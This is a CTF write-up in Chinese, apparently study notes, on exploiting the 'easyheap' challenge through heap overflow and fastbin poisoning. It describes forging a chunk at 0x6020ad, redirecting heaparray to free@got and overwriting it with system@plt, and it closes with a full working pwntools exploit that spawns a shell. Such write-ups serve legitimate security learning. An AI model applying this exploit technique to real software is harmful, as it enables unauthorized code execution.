

---
堆溢出 -> fastbin攻击 -> 任意地址写

## 关键约束绕过

1. **Size检查绕过**：利用bss段已有的`0x7f`值
   
2. **Double-free检查绕过**：通过溢出修改fd而非直接double-free
   
3. **PIE绕过**：程序未开启PIE，GOT地址固定

攻击链：

堆溢出 → 修改fd指针 → 在heaparray附近分配chunk 
→ 修改heaparray指向GOT → 修改GOT内容 → 控制程序流

---



这道题考察的是伪造chunk，具体步骤如下：

先申请两个堆块，再 free chunk1，接着修改chunk1的fd指针，使其指向bss段（因为我们伪造chunk的目的是为了能够修改heaparray数组的元素，所以chunk自然是要在heaparray数组的低地址方向，可以发现这里magic和heaparray两个变量的地址相差0x20）这里经过调试可以发现地址是0x6020b5，但是fd指针指向的是chunk的首地址，因此还要减去0x8，就得到了0x6020ad

接着再malloc两个堆，分别对应的数组下标是1和2，然后让chunk1的内容是/bin/sh\x00，再修改freak chunk使得heaparray\[0]的内容是free@got

最后再edit这个heap，使得该地址(free@got)内容为system@plt，才可以在调用free的时候，调用的是system函数


![Pasted image 20260713143448.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260713143448.png>)

这里可以看到，heaparray后面又几个地址，因为我们在malloc时要校验size，所以这个地址下存储的必须要是0x7x，而0x6020b0就是我们想要的，这里不选用0x6020a0可能是因为用户输入的数据会覆盖stdin的值，导致系统出错。既然找到了0x6020b0，又需要0x7x，所以0x6020b5就是很合适的选择，又因为分配是从-0x8的位置开始分配的，所以还要减0x8

![Pasted image 20260713144050.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260713144050.png>)

![Pasted image 20260713144144.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260713144144.png>)

修改成功，这样我们申请的第二个堆块就是在0x6020ad（我们主要申请的还是0x71）

然后申请两个堆块分别将他们的数据区填充 /bin/sh\x00 和 free@got，

首先chunk2向前溢出，

![Pasted image 20260713144754.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260713144754.png>)

这里从申请堆的位置到heaparray的距离是0x23，所以先填充0x23的junk value
然后将heaparray的值修改为free_got，

接着后续再向chunk0填充，这时候这个地址的值就会被修改为system_plt，接着再free一个chunk，也就是chunk1，由于chunk1的数据区写了/bin/sh，所以就能提权

# exp

```python
from pwn import *
context(arch = 'amd64',os = 'linux',log_level = 'debug')
io = process('./easyheap')
elf = ELF("./easyheap")
# io=remote("8b8ac73416b8bce82b1841c0.tcp-ctf2.dasctf.com", 9999, ssl=True)
#gdb.attach(io,'b *0x400CAE')
def allocate(size,payload):
    io.recvuntil(b"Your choice :")
    io.send(b'1')
    io.recvuntil(b"Size of Heap : ")
    io.send(str(size).encode())
    io.recvuntil(b"Content of heap:")
    io.send(payload)
def fill(index,payload):
    io.recvuntil(b"Your choice :")
    io.send(b'2')
    io.recvuntil(b"Index :")
    io.send(str(index).encode())
    io.recvuntil(b"Size of Heap : ")
    io.send(str(len(payload)).encode())
    io.recvuntil(b"Content of heap : ")
    io.send(payload)
def free(index):
    io.recvuntil(b"Your choice :")
    io.send(b'3')
    io.recvuntil(b"Index :")
    io.send(str(index).encode())
allocate(0x60,b'aaa')
allocate(0x60,b'aaa')
free(1)
#magic = 0x00000000006020C0
payload = b'a'*0x68 + p64(0x71) + p64(0x6020ad)
fill(0,payload)
allocate(0x60,b'/bin/sh\x00')
#heaparray = 0x6020e0
payload = b'a'*0x23 + p64(elf.got["free"])
allocate(0x60,payload)
gdb.attach(io)
payload = p64(elf.plt["system"])
fill(0,payload)
free(1)
io.interactive()
```